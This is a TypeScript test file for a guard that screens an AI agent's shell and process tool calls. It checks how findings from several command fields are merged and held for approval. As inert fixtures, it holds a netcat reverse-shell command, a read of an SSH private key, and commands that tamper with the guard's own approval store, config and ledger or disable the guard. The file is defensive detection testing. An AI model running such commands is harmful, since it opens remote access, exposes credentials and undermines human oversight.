/**
 * One call, two findings of the same severity. The one that wins gives
 * decision, severity, family, action and reason; the verdict also lists the
 * self-protection and prompt-only signals of the other one, with their matches,
 * and keeps a persistence signal. No other signal is added. One exception for
 * the reason: an accepted `process` call with a verb that changes a running
 * command names its prompt-only finding, unless it has a self-protection one.
 *
 * Fixtures are text. Nothing in them is ever run.
 */
import { afterEach, beforeEach, describe, expect, it } from '@jest/globals';
import {
  __furtherJudgingForTest, evaluateToolCall, GUARD_PROMPT_ONLY_SIGNALS, GUARD_SELF_PROTECTION_SIGNALS, OPENCLAW_EXEC_PERSISTENCE_SIGNAL,
  type ToolGuardVerdict,
} from '../tool-action-guard.js';
import { brokerDecision } from '../approval-broker.js';
import { FROZEN_CORPUS } from './fixtures/adr002/index.js';

const words = (...w: string[]): string => w.join(' ');
/** A command that is blocked. */
const BLOCKED = FROZEN_CORPUS.find(f => f.id === '504/leading-backslash-control')?.args?.command as string;
const ORDINARY = words('git', 'push', '--force', 'origin', 'main');
const ORDINARY_2 = words('su' + 'do', 'systemctl', 'stop', 'nginx');
const PROMPT_ONLY = words('n' + 'c', '-e', '/bin/sh', 'h', '4444');
const STORE = '~/.shieldcortex';
const FLOOR = words('echo {} >>', `${STORE}/approvals/guard-readiness-transitions.jsonl`);

/** Second findings, with the signal each one adds. */
const SECOND: Array<[signal: string, command: string]> = [
  ['reverse-shell', PROMPT_ONLY],
  ['touch-approval-store', FLOOR],
  ['touch-guard-config', words('echo {} >', `${STORE}/config.json`)],
  ['touch-decisions-ledger', words('echo x >>', `${STORE}/DECISIONS.md`)],
  ['disable-action-guard', words('shieldcortex', 'config', '--action-guard-disable')],
];
const TOOLS = ['Bash', 'exec', 'shell', 'terminal', 'mcp__host__run_command'];
const FIELDS = ['cmd', 'script', 'args', 'argv'];

const as = (field: string, command: string): unknown => (field === 'argv' ? command.split(' ') : command);
/** What the second finding must leave as it is. */
const answer = (v: ToolGuardVerdict) => ({
  decision: v.decision, severity: v.severity, family: v.family, action: v.action, reason: v.reason,
  persistenceLift: v.persistenceLift, reviewedScripts: v.reviewedScripts,
});
const names = (v: ToolGuardVerdict): string[] => (v.matches ?? []).map(m => m.signal);

/** `both` is `alone` plus exactly `added`, after the signals `alone` has. */
function expectAdded(both: ToolGuardVerdict, alone: ToolGuardVerdict, added: string[]): void {
  expect(answer(both)).toEqual(answer(alone));
  expect(both.signals).toEqual([...alone.signals, ...added]);
}

describe('two command fields', () => {
  it('each fixture is held on its own, with the signal it is named for', () => {
    for (const [signal, command] of SECOND) {
      const v = evaluateToolCall('Bash', { command });
      expect({ command, d: v.decision, s: v.severity, has: v.signals.includes(signal) })
        .toEqual({ command, d: 'require_approval', s: 'dangerous', has: true });
    }
    expect(evaluateToolCall('Bash', { command: ORDINARY }).signals).toEqual(['git-force-push']);
  });

  describe.each(TOOLS)('%s', (tool) => {
    const alone = evaluateToolCall(tool, { command: ORDINARY });

    it.each(FIELDS)('an ordinary command, and in %s a finding that only makes release harder', (field) => {
      for (const [signal, command] of SECOND) {
        const both = evaluateToolCall(tool, { command: ORDINARY, [field]: as(field, command) });
        expectAdded(both, alone, [signal]);
        expect({ signal, matches: names(both) }).toEqual({ signal, matches: ['git-force-push', signal] });
      }
    });

    it.each(FIELDS)('the reverse order: an ordinary command in %s adds nothing', (field) => {
      for (const [, command] of SECOND) {
        expect(evaluateToolCall(tool, { command, [field]: as(field, ORDINARY) })).toEqual(evaluateToolCall(tool, { command }));
      }
    });

    it('the added row is the row the second finding has on its own, also for args as a list', () => {
      for (const [signal, command] of SECOND) {
        const own = (evaluateToolCall(tool, { command }).matches ?? []).filter(m => m.signal === signal);
        expect(own.length).toBeGreaterThan(0);
        const both = evaluateToolCall(tool, { command: ORDINARY, args: command.split(' ') });
        expectAdded(both, alone, [signal]);
        expect(both.matches).toEqual([...(alone.matches ?? []), ...own]);
      }
    });

    it('two findings in fields other than command', () => {
      for (const [signal, command] of SECOND) {
        expectAdded(evaluateToolCall(tool, { cmd: ORDINARY, script: command }), alone, [signal]);
      }
    });

    it('three findings: every signal of the later ones, once', () => {
      const both = evaluateToolCall(tool, { command: ORDINARY, cmd: PROMPT_ONLY, script: FLOOR, args: PROMPT_ONLY });
      expect(answer(both)).toEqual(answer(alone));
      expect([...both.signals].sort()).toEqual(['git-force-push', 'reverse-shell', 'touch-approval-store']);
      expect([...names(both)].sort()).toEqual(['git-force-push', 'reverse-shell', 'touch-approval-store']);
    });

    it('an ordinary second finding adds nothing', () => {
      for (const field of FIELDS) {
        expect(evaluateToolCall(tool, { command: ORDINARY, [field]: as(field, ORDINARY_2) })).toEqual(alone);
      }
    });

    it('a second finding with both kinds adds only the one that makes release harder', () => {
      const both = evaluateToolCall(tool, { command: ORDINARY, cmd: `${ORDINARY_2}; ${PROMPT_ONLY}` });
      expect(evaluateToolCall(tool, { command: `${ORDINARY_2}; ${PROMPT_ONLY}` }).signals).toContain('privilege-escalation');
      expectAdded(both, alone, ['reverse-shell']);
    });

    it('a second finding of a lower severity adds nothing', () => {
      expect(evaluateToolCall(tool, { command: ORDINARY, cmd: 'ls -la' })).toEqual(alone);
    });

    it('a blocked call lists the signals of the finding that blocks it', () => {
      const block = evaluateToolCall(tool, { cmd: BLOCKED });
      expect({ d: block.decision, s: block.severity }).toEqual({ d: 'block', s: 'catastrophic' });
      for (const [, command] of SECOND) {
        expect(evaluateToolCall(tool, { command, cmd: BLOCKED })).toEqual(block);
        expect(evaluateToolCall(tool, { cmd: command, script: BLOCKED })).toEqual(block);
      }
    });
  });
});

describe('other stages of the same call', () => {
  it('exec that persists keeps the persistence signal, the reason and the order', () => {
    const alone = evaluateToolCall('exec', { command: ORDINARY, durable: true });
    expect(alone.signals).toEqual(['git-force-push', OPENCLAW_EXEC_PERSISTENCE_SIGNAL]);
    for (const [signal, command] of SECOND) {
      expectAdded(evaluateToolCall('exec', { command: ORDINARY, cmd: command, durable: true }), alone, [signal]);
    }
  });

  it('exec held only because it persists: the lift record is the same beside a benign second field', () => {
    const alone = evaluateToolCall('exec', { command: 'ls', durable: true });
    expect(alone.persistenceLift).toBeDefined();
    expect(evaluateToolCall('exec', { command: 'ls', cmd: 'pwd', durable: true })).toEqual(alone);
  });

  it('arguments too deep to read keep both codes, beside the signals of a second finding', () => {
    let deep: unknown = 'x';
    for (let i = 0; i < 40; i++) deep = { a: deep };
    const alone = evaluateToolCall('mcp__host__run_command', { command: ORDINARY, args: deep });
    expect(alone.signals).toEqual(expect.arrayContaining(['git-force-push', 'invalid-tool-input', 'command-evidence-unscannable']));
    expectAdded(evaluateToolCall('mcp__host__run_command', { command: ORDINARY, args: deep, cmd: PROMPT_ONLY }), alone, ['reverse-shell']);
  });

  it('a read-path card keeps its own reason and action', () => {
    const key = '~/.' + 'ssh/id_rsa';
    const call = { path: key, cmd: `cat ${key}` };
    const alone = evaluateToolCall('mcp__host__read_file', call);
    expect({ a: alone.action, s: alone.signals }).toEqual({ a: 'access_secret_path', s: ['touch-sensitive-path'] });
    for (const [signal, command] of SECOND) {
      expectAdded(evaluateToolCall('mcp__host__read_file', { ...call, script: command }), alone, [signal]);
    }
  });
});

describe('scripts judged in several groups', () => {
  // The scripts have a time limit, so the clock is set by the test.
  const realNow = __furtherJudgingForTest.now;
  let clock = 0;
  beforeEach(() => { clock = 0; __furtherJudgingForTest.now = () => clock; });
  afterEach(() => { __furtherJudgingForTest.now = realNow; delete __furtherJudgingForTest.evaluated; });

  const script = (n: number): string => `./s${n}.sh`;
  const run = words(...Array.from({ length: 12 }, (_, n) => `bash ${script(n)};`));
  const CONFIG = words('echo {} >', `${STORE}/config.json`);
  const judge = (args: Record<string, unknown>, last: string) => evaluateToolCall('Bash', args, undefined, {
    resolveScriptSource: (p: string) => (p.endsWith('s0.sh') ? ORDINARY : p.endsWith('s11.sh') ? last : 'echo ok'),
  });

  it('a second command field changes neither the order nor the record of what the scripts add', () => {
    const last = `${CONFIG}\n${FLOOR}`;
    const alone = judge({ command: run }, last);
    expect(alone.signals).toEqual(['git-force-push', 'touch-approval-store', 'touch-guard-config']);
    expect(alone.extraSignals).toEqual(['touch-approval-store', 'touch-guard-config']);
    expect(judge({ command: run, cmd: FLOOR }, last)).toEqual(alone);
    expect(judge({ command: run, cmd: CONFIG }, last)).toEqual(alone);
  });

  it('the signal of a second command field comes after those of the scripts', () => {
    const alone = judge({ command: run }, FLOOR);
    expectAdded(judge({ command: run, cmd: PROMPT_ONLY }, FLOOR), alone, ['reverse-shell']);
  });

  describe('beside text typed through process, in a call whose input is rejected', () => {
    // Every evaluation takes 600 ms, the one of a typed text too. The scripts
    // need two, so they stay inside their 2,000 ms only on their own.
    const typedCall = (last: string, typed: Record<string, unknown>) => {
      clock = 0;
      let evaluations = 0;
      __furtherJudgingForTest.evaluated = () => { evaluations += 1; clock += 600; };
      const v = evaluateToolCall('process', { action: 'write', sessionId: 's1', command: run, ...typed }, undefined, {
        resolveScriptSource: (p: string) => (p.endsWith('s11.sh') ? last : 'echo ok'),
      });
      return { v, evaluations };
    };
    const inAll = (text: string) => ({ data: text, text, literal: text });

    it('a blocked script stays blocked', () => {
      const alone = typedCall(BLOCKED, {});
      expect({ d: alone.v.decision, s: alone.v.severity, n: alone.evaluations }).toEqual({ d: 'block', s: 'catastrophic', n: 2 });
      for (const text of ['ls', ORDINARY, PROMPT_ONLY, FLOOR]) expect(typedCall(BLOCKED, inAll(text)).v).toEqual(alone.v);
    });

    it('every script is checked, and the text is judged once', () => {
      const alone = typedCall('echo ok', {});
      expect({ a: alone.v.action, s: alone.v.signals, n: alone.evaluations })
        .toEqual({ a: 'invalid_tool_input', s: ['invalid-tool-input', 'unknown-keys'], n: 2 });
      expect(typedCall('echo ok', inAll('ls'))).toEqual({ v: alone.v, evaluations: 5 });
      expectAdded(typedCall('echo ok', inAll(PROMPT_ONLY)).v, alone.v, ['reverse-shell']);
    });
  });
});

describe('a rejected field beside a finding in the accepted ones', () => {
  it.each(['Bash', 'shell', 'terminal'])('%s: the rejection answers and lists the signal', (tool) => {
    const alone = evaluateToolCall(tool, { command: 'ls', surplus: 'x' });
    expect({ a: alone.action, s: alone.signals }).toEqual({ a: 'invalid_tool_input', s: ['invalid-tool-input', 'unknown-keys'] });
    for (const [signal, command] of SECOND) {
      const both = evaluateToolCall(tool, { command, surplus: 'x' });
      expectAdded(both, alone, [signal]);
      expect(names(both)).toEqual([signal]);
    }
    expect(evaluateToolCall(tool, { command: ORDINARY, surplus: 'x' })).toEqual(alone);
  });

  it('exec: the same for a field of the wrong type', () => {
    const alone = evaluateToolCall('exec', { command: 'ls', durable: 'x' });
    expect(alone.action).toBe('invalid_tool_input');
    for (const [signal, command] of SECOND) {
      expectAdded(evaluateToolCall('exec', { command, durable: 'x' }), alone, [signal]);
    }
    expect(evaluateToolCall('exec', { command: ORDINARY, durable: 'x' })).toEqual(alone);
  });
});

describe('text typed through OpenClaw process', () => {
  const typed = (action: string, payload: Record<string, unknown>) => evaluateToolCall('process', { action, sessionId: 's1', ...payload });
  const FLOOR_TEXT = /^OpenClaw process (data|text|literal) payload touches the guard's own state \[rule: touch-approval-store;/;
  const HOLD_TEXT = /^OpenClaw process (data|text|literal) payload is a command only an operator may approve \[rule: reverse-shell;/;
  const OWN = 'openclaw-process-mutate';

  describe.each(['write', 'send-keys', 'submit', 'paste', 'kill', 'clear', 'remove'])('%s', (action) => {
    it.each(['data', 'text', 'literal'])('%s with an ordinary command keeps the answer of the verb', (key) => {
      const v = typed(action, { [key]: ORDINARY });
      expect(v).toEqual(typed(action, { [key]: 'ls' }));
      expect(v.signals).toEqual([OWN]);
      expect(v.reason).toMatch(/this changes a running command/);
    });

    it.each(['data', 'text', 'literal'])('%s: the reason names the finding', (key) => {
      const floor = typed(action, { [key]: FLOOR });
      expect(floor.signals).toEqual([OWN, 'touch-approval-store']);
      expect(floor.reason).toMatch(FLOOR_TEXT);

      const hold = typed(action, { [key]: PROMPT_ONLY });
      expect(hold.signals).toEqual([OWN, 'reverse-shell']);
      expect(names(hold)).toEqual(['reverse-shell']);
      expect(hold.reason).toMatch(HOLD_TEXT);
      expect(hold.reason).not.toMatch(/own state/);

      const both = typed(action, { [key]: `${PROMPT_ONLY}; ${FLOOR}` });
      expect(both.signals).toEqual([OWN, 'touch-approval-store', 'reverse-shell']);
      expect(names(both)).toEqual(['touch-approval-store', 'reverse-shell']);
      expect(both.reason).toMatch(FLOOR_TEXT);

      for (const v of [floor, hold, both]) {
        expect({ d: v.decision, s: v.severity, f: v.family, a: v.action })
          .toEqual({ d: 'require_approval', s: 'dangerous', f: 'exec', a: 'execute_command' });
      }
    });

    it('two payload fields: the self-protection reason is used in either order', () => {
      for (const payload of [{ data: PROMPT_ONLY, text: FLOOR }, { data: FLOOR, text: PROMPT_ONLY }]) {
        const v = typed(action, payload);
        expect(v.signals).toEqual([OWN, 'touch-approval-store', 'reverse-shell']);
        expect(v.reason).toMatch(FLOOR_TEXT);
      }
    });
  });

  it('an unknown or missing action keeps its own answer, with the prompt-only signal', () => {
    expectAdded(typed('other', { data: PROMPT_ONLY }), typed('other', { data: 'ls' }), ['reverse-shell']);
    const noAction = (data: string) => evaluateToolCall('process', { sessionId: 's1', data });
    expectAdded(noAction(PROMPT_ONLY), noAction('ls'), ['reverse-shell']);
  });

  it('an unknown or missing action beside a self-protection finding gives the answer of the finding', () => {
    const judge = { assessment: 'malicious' as const, confidence: 1, inContext: true, injectionSuspected: false, rationale: 'fixed' };
    for (const v of [typed('other', { data: FLOOR }), evaluateToolCall('process', { sessionId: 's1', data: FLOOR })]) {
      expect(v).toEqual(typed('write', { data: FLOOR }));
      expect(v.signals).toEqual([OWN, 'touch-approval-store']);
      expect(brokerDecision({ tool: 'process', toolInput: {}, verdict: v, judge }).outcome).toBe('harden');
    }
  });

  it.each(['poll', 'log', 'list'])('%s allows ordinary and prompt-only text and holds self-protection text', (action) => {
    const alone = typed(action, {});
    expect({ d: alone.decision, s: alone.signals }).toEqual({ d: 'allow', s: ['openclaw-process-inspect'] });
    for (const data of [ORDINARY, PROMPT_ONLY]) expect(typed(action, { data })).toEqual(alone);
    const held = typed(action, { data: FLOOR });
    expect({ d: held.decision, s: held.signals }).toEqual({ d: 'require_approval', s: [OWN, 'touch-approval-store'] });
  });

  it.each([
    ['a command field', { command: 'ls' }],
    ['a field of the wrong type', { timeout: 'x' }],
  ])('a call rejected for %s lists the signal of its typed text', (_name, stray) => {
    for (const action of ['write', 'poll', 'other']) {
      const alone = typed(action, { data: 'ls', ...stray });
      expect({ a: alone.action, s: alone.signals[0] }).toEqual({ a: 'invalid_tool_input', s: 'invalid-tool-input' });
      for (const key of ['data', 'text', 'literal']) {
        for (const [signal, command] of SECOND) {
          const both = typed(action, { [key]: command, ...stray });
          expectAdded(both, alone, [signal]);
          expect(names(both)).toEqual([signal]);
        }
        expect(typed(action, { [key]: ORDINARY, ...stray })).toEqual(alone);
      }
    }
    expect(typed('write', { data: PROMPT_ONLY, text: FLOOR, ...stray }).signals.slice(-2)).toEqual(['touch-approval-store', 'reverse-shell']);
  });
});

it('the added signals are all on the lists the approval rules read', () => {
  const lists = [...GUARD_SELF_PROTECTION_SIGNALS, ...GUARD_PROMPT_ONLY_SIGNALS];
  for (const [signal] of SECOND) expect(lists).toContain(signal);
  for (const s of GUARD_SELF_PROTECTION_SIGNALS) expect(SECOND.map(([x]) => x)).toContain(s);
});
